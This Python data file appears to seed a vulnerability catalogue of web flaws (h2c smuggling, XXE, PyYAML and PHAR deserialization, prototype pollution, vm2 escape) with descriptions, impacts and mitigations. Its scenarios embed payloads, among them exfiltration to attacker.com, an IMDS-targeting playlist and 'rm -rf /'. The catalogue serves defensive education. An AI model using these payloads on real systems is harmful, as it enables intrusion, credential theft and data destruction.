WEB_EXTENDED4_VULNS = [
    {
        "slug": "h2c-smuggling-request-tunnelling",
        "title": "HTTP/2 Cleartext (h2c) Request Smuggling",
        "category_slug": "web",
        "parent_slug": "http-request-smuggling",
        "severity": "Critical",
        "platform_tags": ["web"],
        "description": (
            "HTTP/2 Cleartext (h2c) smuggling occurs when an intermediary (like a reverse proxy) supports "
            "upgrading a connection from HTTP/1.1 to HTTP/2 via the 'Upgrade: h2c' header, but fails to "
            "correctly handle the subsequent tunneled traffic. If the proxy forwards the 'Upgrade' and "
            "'Connection' headers to a backend that also supports h2c, a persistent tunnel is established. "
            "The attacker can then send HTTP/2 frames through this tunnel, which the proxy ignores as opaque "
            "data. This allows the attacker to bypass proxy-level security controls, routing rules, and "
            "authentication checks by communicating directly with the backend over the established tunnel."
        ),
        "impact": (
            "Successful h2c smuggling allows an attacker to bypass all security logic implemented at the "
            "reverse proxy layer. This includes WAF rules, path-based access control lists (ACLs), "
            "authentication requirements, and internal routing restrictions. An attacker could potentially "
            "access administrative endpoints, internal-only APIs, or perform other unauthorized actions "
            "on the backend server as if they were directly connected to it, bypassing the perimeter "
            "defenses entirely."
        ),
        "mitigations": [
            "Disable support for HTTP/2 Cleartext (h2c) upgrades on the reverse proxy and backend servers",
            "Configure reverse proxies to drop 'Upgrade: h2c' headers and related 'Connection' hop-by-hop headers",
            "Use only encrypted HTTP/2 (h2) over TLS to avoid the cleartext upgrade mechanism",
            "Implement robust backend authentication that does not rely solely on proxy-level checks",
            "Ensure that proxies are updated to versions that correctly handle or reject h2c upgrade requests",
        ],
        "cwe_ids": ["CWE-444"],
        "owasp_refs": ["A04:2021"],
        "cve_ids": [],
        "scenario": (
            "A corporate reverse proxy restricts access to /admin to internal IP addresses. An attacker sends "
            "a request with 'Upgrade: h2c' and 'Connection: Upgrade'. The proxy forwards it to the backend. "
            "The backend accepts the upgrade, and the proxy starts tunneling. The attacker then sends an "
            "HTTP/2 GET request for /admin through the tunnel. Since the proxy sees this as data within "
            "the established connection, it does not apply the /admin restriction, and the backend "
            "serves the administrative page."
        ),
        "references": [
            "https://assetnote.io/resources/research/h2c-smuggling-in-the-wild",
            "https://bishopfox.com/blog/h2c-smuggling-request-tunneling",
        ],
        "tags": ["http2", "h2c", "request-smuggling", "bypass", "tunneling"],
    },
    {
        "slug": "graphql-nosql-injection-operator-abuse",
        "title": "GraphQL NoSQL Injection via Operator Abuse",
        "category_slug": "web",
        "parent_slug": "nosql-injection",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "description": (
            "GraphQL endpoints often serve as gateways to NoSQL databases like MongoDB. If the GraphQL "
            "resolver passes user-supplied arguments directly into a NoSQL query without validation or "
            "type enforcement, an attacker can inject NoSQL operators. For example, if an argument "
            "expected to be a string is instead provided as an object containing an operator like '$ne' "
            "(not equal), the logic of the query can be completely subverted. This is particularly "
            "effective in filtering or search queries where an attacker can bypass authorization checks "
            "by ensuring a query always returns true or matches unintended records."
        ),
        "impact": (
            "Abusing NoSQL operators in GraphQL queries can lead to unauthorized data disclosure, "
            "authentication bypass, and potentially data modification. An attacker could exfiltrate "
            "sensitive user information by systematically testing values with operators like '$gt' (greater than) "
            "or '$regex'. In some cases, it can be used to bypass login screens by submitting a query "
            "where the password is '{ \"$ne\": \"wrong-password\" }', which evaluates to true for "
            "any account, allowing the attacker to login as any user."
        ),
        "mitigations": [
            "Strictly validate and sanitize all user input before passing it to NoSQL database queries",
            "Use a schema validation library to enforce that GraphQL arguments match expected types (e.g., String, not Object)",
            "Avoid using 'flexible' query builders that automatically interpret objects as operators",
            "Implement a whitelist of allowed NoSQL operators and reject any input containing others",
            "Apply the principle of least privilege to the database user account used by the GraphQL resolver",
        ],
        "cwe_ids": ["CWE-943"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A GraphQL query 'user(id: String)' is implemented by a resolver that calls "
            "'db.users.find({ _id: id })'. An attacker sends the query with 'id: { \"$ne\": null }'. "
            "The resolver executes 'db.users.find({ _id: { \"$ne\": null } })', which returns the "
            "first user in the database instead of a specific one, effectively leaking data or "
            "bypassing an ID-based lookup."
        ),
        "references": [
            "https://cheatsheetseries.owasp.org/cheatsheets/NoSQL_Injection_Prevention_Cheat_Sheet.html",
        ],
        "tags": ["graphql", "nosql", "injection", "mongodb", "operator-abuse"],
    },
    {
        "slug": "ssrf-via-ffmpeg-m3u8-playlist",
        "title": "SSRF via FFmpeg M3U8 Playlist Processing",
        "category_slug": "web",
        "parent_slug": "ssrf",
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Applications that process video uploads or URLs using FFmpeg are often vulnerable to SSRF "
            "through malicious M3U8 playlist files. An M3U8 file can contain pointers to other files or "
            "network resources. By crafting a playlist that includes an external URL or a local file path "
            "as a video segment, an attacker can force FFmpeg to make a request to that resource when it "
            "attempts to process or transcode the video. If the response is then embedded in the output "
            "video file or reflected in error messages, the attacker can exfiltrate sensitive data."
        ),
        "impact": (
            "This vulnerability allows an attacker to perform Server-Side Request Forgery, enabling them "
            "to probe internal network services, access cloud metadata services (like AWS IMDS), and "
            "read local files on the server (e.g., /etc/passwd). Since FFmpeg is a powerful tool often "
            "running with significant privileges, this can lead to full host compromise if the attacker "
            "can read configuration files containing credentials or secrets."
        ),
        "mitigations": [
            "Disable support for network protocols in FFmpeg (e.g., -protocols 'file,http,https')",
            "Restrict FFmpeg's access to only specific, allowed file extensions and protocols",
            "Run FFmpeg in a sandboxed or containerized environment with no network access",
            "Sanitize M3U8 files to remove any external URLs or absolute file paths before processing",
            "Use a hardened version of FFmpeg with unnecessary features and decoders disabled",
        ],
        "cwe_ids": ["CWE-918"],
        "owasp_refs": ["A10:2021"],
        "cve_ids": ["CVE-2016-1897", "CVE-2016-1898"],
        "scenario": (
            "A video sharing site allows users to provide a URL to a video. An attacker provides a URL "
            "to a malicious .m3u8 file: '#EXTM3U\n#EXT-X-MEDIA-SEQUENCE:0\n#EXTINF:10.0,\nhttp://169.254.169.254/latest/meta-data/iam/security-credentials/'. "
            "When the server's FFmpeg worker processes the URL, it makes a request to the AWS metadata "
            "service and potentially leaks the IAM role credentials in the transcoding logs or output."
        ),
        "references": [
            "https://www.blackhat.com/docs/us-16/materials/us-16-Ermishkin-A-New-Era-Of-SSRF-Exploiting-URL-Parser-Inconsistencies-In-PHP-wp.pdf",
        ],
        "tags": ["ssrf", "ffmpeg", "video-processing", "m3u8", "metadata-leak"],
    },
    {
        "slug": "blind-xxe-via-xlsx-excel-processing",
        "title": "Blind XXE via XLSX Excel File Processing",
        "category_slug": "web",
        "parent_slug": "xxe",
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Modern Excel files (.xlsx) are actually ZIP archives containing XML files. When an "
            "application parses an uploaded Excel file, it often uses an XML library to process the "
            "internal XML components (like workbook.xml or sharedStrings.xml). If the XML parser is "
            "not configured to disable external entities, an attacker can modify the XML within the "
            "XLSX file to include an external entity pointing to a remote server. In a blind XXE "
            "attack, the attacker uses Out-of-Band (OAST) techniques to exfiltrate data by forcing "
            "the server to make an HTTP request to an attacker-controlled listener, carrying the "
            "content of a local file in the URL."
        ),
        "impact": (
            "Blind XXE via XLSX allows an attacker to read arbitrary files from the server's filesystem, "
            "even if the application does not return the content of the XML directly. This can result "
            "in the theft of source code, configuration files, environment variables, and SSH keys. "
            "Furthermore, it can be used to perform internal port scanning and launch SSRF attacks "
            "against internal services that are not otherwise accessible from the internet."
        ),
        "mitigations": [
            "Configure XML parsers to completely disable Document Type Definition (DTD) processing",
            "Disable the support for external entities and external DTDs in the XML library (e.g., setFeature('http://apache.org/xml/features/disallow-doctype-decl', true))",
            "Use secure, up-to-date libraries for parsing XLSX files that are known to be safe by default",
            "Implement strict file upload validation to ensure only legitimate Excel files are processed",
            "Run the file processing service in a low-privilege environment with restricted network access",
        ],
        "cwe_ids": ["CWE-611"],
        "owasp_refs": ["A05:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker downloads a legitimate .xlsx file, renames it to .zip, and extracts it. They "
            "edit 'xl/workbook.xml' to add: '<!DOCTYPE x [ <!ENTITY % file SYSTEM \"file:///etc/passwd\"> "
            "<!ENTITY % eval \"<!ENTITY &#x25; error SYSTEM 'http://attacker.com/?%file;'>\"> %eval; %error; ]>'. "
            "They re-zip and rename it to .xlsx, then upload it. The server's XML parser triggers "
            "the entity, sending the content of /etc/passwd to the attacker's server."
        ),
        "references": [
            "https://portswigger.net/web-security/xxe/blind",
            "https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing",
        ],
        "tags": ["xxe", "xlsx", "excel", "blind", "oast"],
    },
    {
        "slug": "php-phar-deserialization-rce",
        "title": "PHP PHAR Metadata Deserialization (RCE)",
        "category_slug": "web",
        "parent_slug": "insecure-deserialization",
        "severity": "Critical",
        "platform_tags": ["web"],
        "description": (
            "PHP PHAR (PHP Archive) files contain a metadata section that is automatically "
            "deserialized when certain filesystem functions (like file_exists(), file_get_contents(), "
            "etc.) are called on a 'phar://' stream wrapper. If an attacker can upload a malicious "
            "PHAR file (possibly disguised as an image) and then trigger a filesystem operation "
            "on that file using the phar:// wrapper, they can achieve arbitrary code execution. "
            "This exploit relies on 'POP chains' (Property Oriented Programming) — sequences of "
            "magic methods (__wakeup, __destruct) in the application's codebase or its dependencies "
            "that can be chained together to perform dangerous operations during deserialization."
        ),
        "impact": (
            "PHAR deserialization is a highly critical vulnerability that leads to full Remote Code Execution (RCE). "
            "An attacker can execute arbitrary commands on the server, gain a persistent shell, "
            "access the database, and pivot into the internal network. This vulnerability is "
            "particularly dangerous because it can be triggered even by seemingly harmless "
            "functions that only check for a file's existence, making it easy to overlook during "
            "security reviews."
        ),
        "mitigations": [
            "Disable the PHAR stream wrapper if it is not required (e.g., by setting 'phar.readonly = 1' in php.ini)",
            "Never allow user-controlled input to start with 'phar://' in filesystem functions",
            "Validate all uploaded files strictly and do not rely on extensions; check the magic bytes",
            "Avoid using filesystem functions on user-controlled paths without rigorous sanitization",
            "Ensure that no dangerous POP chains exist in the application's classes or vendor libraries",
        ],
        "cwe_ids": ["CWE-502"],
        "owasp_refs": ["A08:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker uploads a file named 'avatar.jpg' which is actually a PHAR archive. The "
            "application has a feature to check if a file exists: '/check?path=user/avatar.jpg'. "
            "The attacker changes the request to '/check?path=phar://uploads/user/avatar.jpg'. "
            "PHP's file_exists() triggers the deserialization of the PHAR metadata, executing a "
            "pre-defined POP chain that runs 'system('id')' on the server."
        ),
        "references": [
            "https://encrypters.com/phar-deserialization-vulnerability/",
            "https://blog.orange.tw/2018/08/how-i-chained-4-bugs-to-features-rce-on-amazon.html",
        ],
        "tags": ["php", "phar", "deserialization", "rce", "pop-chain"],
    },
    {
        "slug": "insecure-deserialization-python-pyyaml-unsafe",
        "title": "Insecure Deserialization in Python PyYAML (Unsafe Load)",
        "category_slug": "web",
        "parent_slug": "insecure-deserialization",
        "severity": "Critical",
        "platform_tags": ["web"],
        "description": (
            "PyYAML is a popular Python library for parsing YAML files. Versions prior to 5.1 "
            "provided a 'yaml.load()' function that was unsafe by default, as it could instantiate "
            "arbitrary Python objects. Even in newer versions, using 'yaml.unsafe_load()' or "
            "configuring a 'FullLoader' on untrusted input allows an attacker to execute "
            "arbitrary code. By crafting a YAML document that uses Python-specific tags "
            "(like !!python/object/apply:os.system), an attacker can specify a command to be "
            "executed when the YAML is parsed by the application."
        ),
        "impact": (
            "This vulnerability directly results in Remote Code Execution (RCE) on the server. "
            "The attacker can execute any system command with the privileges of the Python "
            "process, leading to complete server compromise. This is often used to establish "
            "reverse shells, steal environment variables, or exfiltrate sensitive data from "
            "the application's memory or database."
        ),
        "mitigations": [
            "Always use 'yaml.safe_load()' instead of 'yaml.load()' or 'yaml.unsafe_load()' for untrusted input",
            "Update PyYAML to version 5.1 or later, where 'yaml.load()' requires a Loader and 'safe_load' is the standard",
            "If using older versions, ensure that the input is strictly validated against a schema before parsing",
            "Avoid passing user-controlled data directly into any YAML parsing function",
            "Implement a strict Content Security Policy and run the application in a restricted environment",
        ],
        "cwe_ids": ["CWE-502"],
        "owasp_refs": ["A08:2021"],
        "cve_ids": ["CVE-2017-18342", "CVE-2020-14343"],
        "scenario": (
            "A web application accepts a YAML configuration file from the user to customize their "
            "profile. The backend uses 'yaml.load(user_input)'. An attacker uploads a file "
            "containing: '!!python/object/apply:os.system [\"curl http://attacker.com/`id`\"]'. "
            "When the application parses this file, it executes the 'os.system' call, sending the "
            "output of the 'id' command to the attacker's server."
        ),
        "references": [
            "https://github.com/yaml/pyyaml/wiki/PyYAML-Deserialization-Vulnerabilities",
            "https://nvd.nist.gov/vuln/detail/CVE-2017-18342",
        ],
        "tags": ["python", "pyyaml", "deserialization", "rce", "unsafe-load"],
    },
    {
        "slug": "prototype-pollution-leading-to-xss-client-side",
        "title": "Client-Side Prototype Pollution Leading to XSS",
        "category_slug": "web",
        "parent_slug": "prototype-pollution",
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "Client-side prototype pollution occurs when a JavaScript application insecurely merges "
            "user-controlled data (e.g., from URL parameters) into an object. If the merge logic "
            "allows modification of the 'Object.prototype', the attacker can 'pollute' all "
            "objects in the application with a specific property. While pollution itself might "
            "seem benign, it becomes dangerous when the application later uses a polluted "
            "property in a way that affects the DOM. For example, if a library checks for a "
            "property like 'sourceURL' that is normally undefined, but the attacker has "
            "polluted 'Object.prototype.sourceURL', the library might use that attacker-controlled "
            "string to create a script tag, leading to Cross-Site Scripting (XSS)."
        ),
        "impact": (
            "The impact of this vulnerability is equivalent to DOM-based XSS. An attacker can "
            "execute arbitrary JavaScript in the context of the user's session, leading to "
            "session hijacking, theft of CSRF tokens, redirection to malicious sites, or "
            "defacement of the page. This type of XSS is particularly difficult to detect "
            "because the 'sink' (where the script is executed) might be deep within a "
            "third-party library that is not directly under the developer's control."
        ),
        "mitigations": [
            "Use 'Object.create(null)' to create objects that do not inherit from Object.prototype",
            "Implement a recursive merge function that explicitly checks for and blocks '__proto__', 'constructor', and 'prototype' keys",
            "Use 'Object.freeze()' on Object.prototype to prevent any modifications to it",
            "Utilize libraries that are known to be resistant to prototype pollution for object manipulation",
            "Perform strict input validation and sanitization on all data originating from the URL or other client-side sources",
        ],
        "cwe_ids": ["CWE-1321"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A site uses a vulnerable version of a popular library for handling query strings. An "
            "attacker crafts a URL: 'https://example.com/?__proto__[src]=javascript:alert(1)//'. "
            "The library merges this into a global config object. Later, a different script "
            "checks 'if (config.src) { let s = document.createElement(\"script\"); s.src = config.src; ... }'. "
            "Because of prototype pollution, 'config.src' returns the attacker's payload, "
            "resulting in an XSS execution."
        ),
        "references": [
            "https://portswigger.net/research/widespread-prototype-pollution-gadgets",
            "https://github.com/BlackFan/client-side-prototype-pollution",
        ],
        "tags": ["prototype-pollution", "javascript", "xss", "dom-xss", "client-side"],
    },
    {
        "slug": "idor-in-multifactor-authentication-setup",
        "title": "IDOR in Multi-Factor Authentication (MFA) Setup",
        "category_slug": "web",
        "parent_slug": "idor",
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Insecure Direct Object Reference (IDOR) can occur during the setup or modification "
            "of MFA settings if the application uses a predictable identifier to reference "
            "the MFA configuration and fails to verify that the requesting user owns that ID. "
            "An attacker might be able to view the MFA secrets (like TOTP seeds) of other "
            "users or, more dangerously, overwrite another user's MFA device with their "
            "own. This typically happens when the user ID or a configuration ID is "
            "passed in a POST or PUT request and the backend trust it implicitly."
        ),
        "impact": (
            "Successful exploitation of this IDOR allows an attacker to completely bypass "
            "MFA for another user. If the attacker can overwrite a victim's MFA device "
            "with their own, they only need the victim's password to gain full access to "
            "their account. Alternatively, if they can view the victim's TOTP secret, they "
            "can generate valid codes themselves. This leads to account takeover and "
            "undermines the entire security premise of multi-factor authentication."
        ),
        "mitigations": [
            "Always verify that the authenticated user has permission to access or modify the MFA configuration identified by the ID",
            "Avoid using predictable sequential IDs; use non-enumerable UUIDs instead",
            "Do not rely on client-provided user IDs for sensitive operations; use the user ID from the secure session instead",
            "Implement audit logging for all changes to MFA settings to detect and investigate suspicious activity",
            "Require the user's current password or a valid MFA code before allowing changes to MFA configurations",
        ],
        "cwe_ids": ["CWE-639"],
        "owasp_refs": ["A01:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker notices that the request to enable TOTP is 'POST /api/mfa/setup/123' "
            "where '123' is their user ID. They change the ID to '124' (a victim's ID) and "
            "submit the request with their own TOTP secret. The server updates user 124's "
            "MFA configuration to use the attacker's device, allowing the attacker to "
            "log in as the victim after stealing their password."
        ),
        "references": [
            "https://owasp.org/www-project-top-ten/2017/A5_2017-Broken_Access_Control",
        ],
        "tags": ["idor", "mfa", "authentication-bypass", "account-takeover", "logic-flaw"],
    },
    {
        "slug": "web-cache-poisoning-via-header-normalization",
        "title": "Web Cache Poisoning via Header Normalization",
        "category_slug": "web",
        "parent_slug": "web-cache-poisoning",
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Web cache poisoning via header normalization occurs when an intermediary cache "
            "and the backend server interpret or normalize headers differently. For instance, "
            "an attacker might send multiple headers with slightly different casing or "
            "whitespace that the cache considers 'different' (and thus not part of the "
            "cache key) but the backend treats as the same. If the backend reflects the "
            "value of one of these headers in the response, the attacker can 'poison' the "
            "cache with a malicious response (e.g., one containing XSS) that is then "
            "served to all subsequent users of the same cached resource."
        ),
        "impact": (
            "This vulnerability allows an attacker to deliver malicious content to a wide "
            "audience with minimal effort. By poisoning a frequently accessed resource "
            "like a common JavaScript library or the homepage, the attacker can execute "
            "XSS on any user who visits the site. Unlike standard XSS, this does not "
            "require any social engineering to get the victim to click a link; they "
            "simply need to browse the site normally to be compromised."
        ),
        "mitigations": [
            "Ensure that the cache and backend server have consistent header normalization and handling logic",
            "Include all headers that influence the response in the cache key (the 'Vary' header)",
            "Disable caching for responses that reflect user-supplied header values without proper sanitization",
            "Use a Web Application Firewall (WAF) to detect and block requests with suspicious or duplicate headers",
            "Implement a strict Content Security Policy (CSP) to mitigate the impact of any successful XSS via cache poisoning",
        ],
        "cwe_ids": ["CWE-444"],
        "owasp_refs": ["A06:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker finds that the backend reflects the 'X-Forwarded-Host' header in a "
            "script tag. The cache does not include this header in the cache key. The attacker "
            "sends: 'GET / HTTP/1.1\nHost: victim.com\nX-Forwarded-Host: attacker.com\".alert(1)//'. "
            "The backend generates a response with the script. The cache stores this "
            "poisoned response and serves it to all users visiting victim.com, executing "
            "the alert in their browsers."
        ),
        "references": [
            "https://portswigger.net/web-security/web-cache-poisoning",
            "https://cp0stall.github.io/2020/12/25/Web-Cache-Poisoning.html",
        ],
        "tags": ["cache-poisoning", "header-normalization", "xss", "http-headers", "bypass"],
    },
    {
        "slug": "oauth2-token-leakage-via-improper-state-validation",
        "title": "OAuth 2.0 Token Leakage via Improper State Validation",
        "category_slug": "web",
        "parent_slug": "oauth-redirect-uri-bypass",
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "The 'state' parameter in OAuth 2.0 is designed to prevent CSRF and ensure that the "
            "authorization response corresponds to a request initiated by the user. If an "
            "application fails to properly validate the 'state' parameter upon the user's "
            "return from the Identity Provider (IdP), or if it allows the state to be "
            "replayed, an attacker can hijack the authentication flow. In some cases, "
            "improper state handling can also lead to the leakage of the authorization "
            "code or access token to an attacker-controlled site, especially when "
            "combined with an open redirect on the callback URL."
        ),
        "impact": (
            "Successful exploitation leads to account takeover. By tricking a victim into "
            "initiating an OAuth flow with an attacker-controlled state, the attacker can "
            "capture the victim's authorization code and use it to log into the victim's "
            "account on the target application. This completely bypasses the security "
            "benefits of using a third-party IdP and allows the attacker to act on "
            "behalf of the victim."
        ),
        "mitigations": [
            "Mandate the use of a cryptographically strong, non-guessable 'state' parameter for every OAuth request",
            "Verify that the 'state' returned by the IdP matches the 'state' sent in the initial request for that session",
            "Ensure the 'state' parameter is single-use and expires after a short duration",
            "Use the OAuth 2.0 PKCE (Proof Key for Code Exchange) extension even for web applications to provide additional security",
            "Restrict redirect URIs to a strict whitelist and avoid any logic that allows dynamic or partial matches",
        ],
        "cwe_ids": ["CWE-352"],
        "owasp_refs": ["A07:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker initiates an OAuth login and captures the 'state' generated for them. "
            "They then trick a victim into clicking a link that starts a login flow but "
            "uses the attacker's 'state'. When the victim logs in, the IdP redirects back "
            "with the victim's code and the attacker's state. If the app only checks if the "
            "state is valid (and not if it belongs to the current session), the attacker "
            "can use the code to hijack the session."
        ),
        "references": [
            "https://auth0.com/docs/secure/attack-protection/state-parameter",
            "https://portswigger.net/web-security/oauth",
        ],
        "tags": ["oauth2", "csrf", "state-parameter", "account-takeover", "authentication"],
    },
    {
        "slug": "same-site-cookie-bypass-via-subdomain-hijacking",
        "title": "SameSite Cookie Bypass via Subdomain Hijacking",
        "category_slug": "web",
        "parent_slug": "cookie-misconfiguration",
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "The 'SameSite' attribute (Lax or Strict) is intended to protect cookies from "
            "being sent in cross-site requests, mitigating CSRF. However, 'SameSite' "
            "considers different subdomains of the same registrable domain (e.g., "
            "app.example.com and dev.example.com) as the 'same site'. If an attacker "
            "can compromise a less secure subdomain or perform a subdomain takeover, "
            "they can bypass the SameSite protection. From the compromised subdomain, "
            "they can trigger requests to the primary application, and the browser will "
            "include the SameSite cookies because the requests are technically 'same-site'."
        ),
        "impact": (
            "This vulnerability re-enables CSRF attacks against applications that "
            "rely solely on SameSite cookies for protection. An attacker can perform "
            "unauthorized actions on behalf of a logged-in user, such as changing "
            "passwords, updating email addresses, or making purchases. It highlights "
            "that SameSite is not a replacement for traditional CSRF protections "
            "like tokens, especially in organizations with many subdomains."
        ),
        "mitigations": [
            "Implement robust anti-CSRF tokens for all state-changing operations",
            "Regularly audit and secure all subdomains to prevent hijacking or compromise",
            "Use the '__Host-' cookie prefix to ensure cookies are only sent to the domain that set them and not its subdomains",
            "Set the 'Domain' attribute of sensitive cookies to the specific FQDN instead of the registrable domain",
            "Monitor for unauthorized subdomain creations and implement a strict subdomain takeover prevention policy",
        ],
        "cwe_ids": ["CWE-352"],
        "owasp_refs": ["A01:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker takes over 'outdated-blog.company.com'. They host a malicious script "
            "that sends a POST request to 'banking.company.com/transfer'. Even though the "
            "banking app uses 'SameSite=Lax' cookies, the browser includes them because "
            "both domains share 'company.com'. The transfer is successful because the "
            "banking app lacked secondary CSRF tokens."
        ),
        "references": [
            "https://web.dev/articles/samesite-cookies-explained",
            "https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions",
        ],
        "tags": ["samesite", "cookies", "csrf", "subdomain-takeover", "bypass"],
    },
    {
        "slug": "css-injection-via-recursive-import",
        "title": "CSS Injection via Recursive @import",
        "category_slug": "web",
        "parent_slug": "css-injection",
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "CSS injection occurs when an attacker can inject malicious CSS rules into a web page. "
            "A particularly powerful technique involves using '@import' to include external "
            "stylesheets. By using recursive imports or long-polling CSS requests, an "
            "attacker can systematically leak sensitive information from the page, such "
            "as CSRF tokens or user data hidden in the DOM. This is achieved by using "
            "CSS attribute selectors that trigger a request to an attacker-controlled "
            "URL when a specific character matches a value (e.g., input[value^='a'] { "
            "background: url('//attacker.com/leak/a'); })."
        ),
        "impact": (
            "While CSS injection cannot directly execute JavaScript, it can be used for "
            "highly effective data exfiltration. An attacker can steal sensitive tokens "
            "needed for other attacks (like CSRF) or sensitive PII displayed on the "
            "page. In some browsers and contexts, CSS injection can also be used to "
            "completely change the appearance of the site, facilitate phishing attacks, "
            "or even achieve XSS if the browser supports legacy features like 'expression()'."
        ),
        "mitigations": [
            "Strictly sanitize all user-supplied data that is reflected in CSS or style attributes",
            "Implement a strong Content Security Policy (CSP) that restricts 'style-src' to trusted origins and disables 'unsafe-inline'",
            "Use a CSS sanitizer library to remove dangerous constructs like '@import', 'url()', and attribute selectors from user input",
            "Prefer using class names or predefined styles rather than allowing users to provide raw CSS",
            "Encode characters like '<', '>', and '&' to prevent them from being interpreted as HTML or CSS delimiters",
        ],
        "cwe_ids": ["CWE-74"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A profile page allows users to set a custom 'theme color' which is placed in a "
            "<style> tag. An attacker provides: 'x; @import url(\"//attacker.com/leak.css\");'. "
            "The attacker's server then serves CSS that uses attribute selectors to "
            "brute-force the CSRF token character by character, sending each match "
            "back to the attacker's server via background-image URLs."
        ),
        "references": [
            "https://www.netsparker.com/blog/web-security/private-data-stolen-css-injection/",
            "https://github.com/invicti/css-injection-demo",
        ],
        "tags": ["css-injection", "data-exfiltration", "csp", "attribute-selectors", "leak"],
    },
    {
        "slug": "ruby-on-rails-arbitrary-file-disclosure-cve-2019-5418",
        "title": "Ruby on Rails Arbitrary File Disclosure (CVE-2019-5418)",
        "category_slug": "web",
        "parent_slug": "path-traversal",
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "This vulnerability exists in the Action View component of Ruby on Rails. It "
            "allows an attacker to read arbitrary files from the server's filesystem by "
            "manipulating the 'Accept' header of an HTTP request. The flaw stems from "
            "how Rails handles file extension resolution when rendering templates. If "
            "the 'Accept' header contains a specially crafted path traversal string, "
            "the application can be tricked into serving any file that the application "
            "process has permission to read, bypassing intended template restrictions."
        ),
        "impact": (
            "An attacker can read sensitive files such as '/etc/passwd', database "
            "configurations (database.yml), source code, and environment secrets. "
            "This information disclosure can lead to full system compromise, as it "
            "often reveals credentials for the database or other internal services, "
            "or the secret key base used to sign session cookies, which can then "
            "be used for insecure deserialization attacks."
        ),
        "mitigations": [
            "Update Ruby on Rails to a patched version (e.g., 5.2.2.1, 5.1.6.2, 5.0.7.2, or 4.2.11.1)",
            "If updating is not possible, apply the official security patches provided by the Rails team",
            "Implement a WAF rule to detect and block path traversal sequences in the 'Accept' header",
            "Ensure the application process runs with the minimum necessary filesystem permissions",
            "Regularly scan dependencies for known vulnerabilities using tools like 'bundler-audit'",
        ],
        "cwe_ids": ["CWE-22"],
        "owasp_refs": ["A05:2021"],
        "cve_ids": ["CVE-2019-5418"],
        "scenario": (
            "An attacker sends a request to a Rails app with the header: 'Accept: "
            "../../../../../../../../etc/passwd{{'. The double curly braces are a "
            "crucial part of the exploit for certain Rails versions. The server "
            "incorrectly interprets this as a requested format and renders the "
            "content of the password file in the response body."
        ),
        "references": [
            "https://groups.google.com/g/rubyonrails-security/c/pFRKI96q8hQ",
            "https://www.exploit-db.com/exploits/46585",
        ],
        "tags": ["rails", "ruby", "path-traversal", "file-disclosure", "cve-2019-5418"],
    },
    {
        "slug": "nodejs-vm2-sandbox-escape-via-proxy-object",
        "title": "Node.js vm2 Sandbox Escape via Proxy Object",
        "category_slug": "web",
        "parent_slug": "command-injection",
        "severity": "Critical",
        "platform_tags": ["web"],
        "description": (
            "The 'vm2' library is a popular Node.js sandbox used to execute untrusted code in a "
            "restricted environment. Multiple vulnerabilities have been discovered that allow "
            "untrusted code to 'escape' the sandbox by exploiting how Node.js handles "
            "Proxy objects and error handling. By creating a malicious Proxy or triggering "
            "a specific exception, an attacker can gain access to objects outside the "
            "sandbox, such as the global 'process' object, which can then be used to "
            "execute arbitrary system commands via 'require('child_process').exec()'."
        ),
        "impact": (
            "A sandbox escape results in full Remote Code Execution (RCE) on the host system. "
            "The attacker can bypass all restrictions intended by the sandbox, execute "
            "arbitrary shell commands, access the filesystem, and potentially move "
            "laterally through the network. This is extremely critical for applications "
            "that allow users to run custom scripts, such as plugin systems, online "
            "IDEs, or automation platforms."
        ),
        "mitigations": [
            "Stop using 'vm2' as it is no longer maintained and has numerous unpatchable escape vectors",
            "Migrate to more secure alternatives like 'isolated-vm' or run untrusted code in a dedicated, ephemeral container/micro-VM",
            "Ensure Node.js is updated to the latest version to benefit from core security fixes",
            "Apply strict resource limits (CPU, memory) and network isolation to any process running untrusted code",
            "Implement a strong Content Security Policy and monitor for suspicious system calls",
        ],
        "cwe_ids": ["CWE-94"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": ["CVE-2023-30547", "CVE-2023-29017", "CVE-2023-29199"],
        "scenario": (
            "An attacker provides a malicious script to an automation platform that uses "
            "vm2 to run user tasks. The script uses a Proxy object to intercept "
            "calls and eventually reach the host's 'Error.prepareStackTrace' function, "
            "allowing it to access the 'process' object and run 'process.mainModule.require('child_process').execSync('rm -rf /')'."
        ),
        "references": [
            "https://github.com/patriksimek/vm2/security/advisories/GHSA-ch36-j479-8Cf7",
            "https://gist.github.com/leesh3288/381b23054da6b2d5ddd34c1b757b98a0",
        ],
        "tags": ["nodejs", "vm2", "sandbox-escape", "rce", "javascript"],
    },
    {
        "slug": "server-side-prototype-pollution-in-express-js",
        "title": "Server-Side Prototype Pollution in Express.js",
        "category_slug": "web",
        "parent_slug": "prototype-pollution",
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Server-side prototype pollution in Express.js typically occurs when an application "
            "uses a library to parse nested query strings or JSON bodies into objects and "
            "then merges these objects insecurely. If an attacker can inject a '__proto__' "
            "property into the global 'Object.prototype' on the server, it can affect the "
            "behavior of the entire application. This can lead to various outcomes, from "
            "bypassing logic checks (by polluting a property used in a conditional) to "
            "Remote Code Execution (RCE) if the polluted property is used by a library "
            "to execute commands or load files (e.g., polluting 'shell' or 'env' in 'child_process')."
        ),
        "impact": (
            "The impact varies from Denial of Service (by crashing the process) to full RCE. "
            "It is particularly dangerous because it is persistent; once the prototype is "
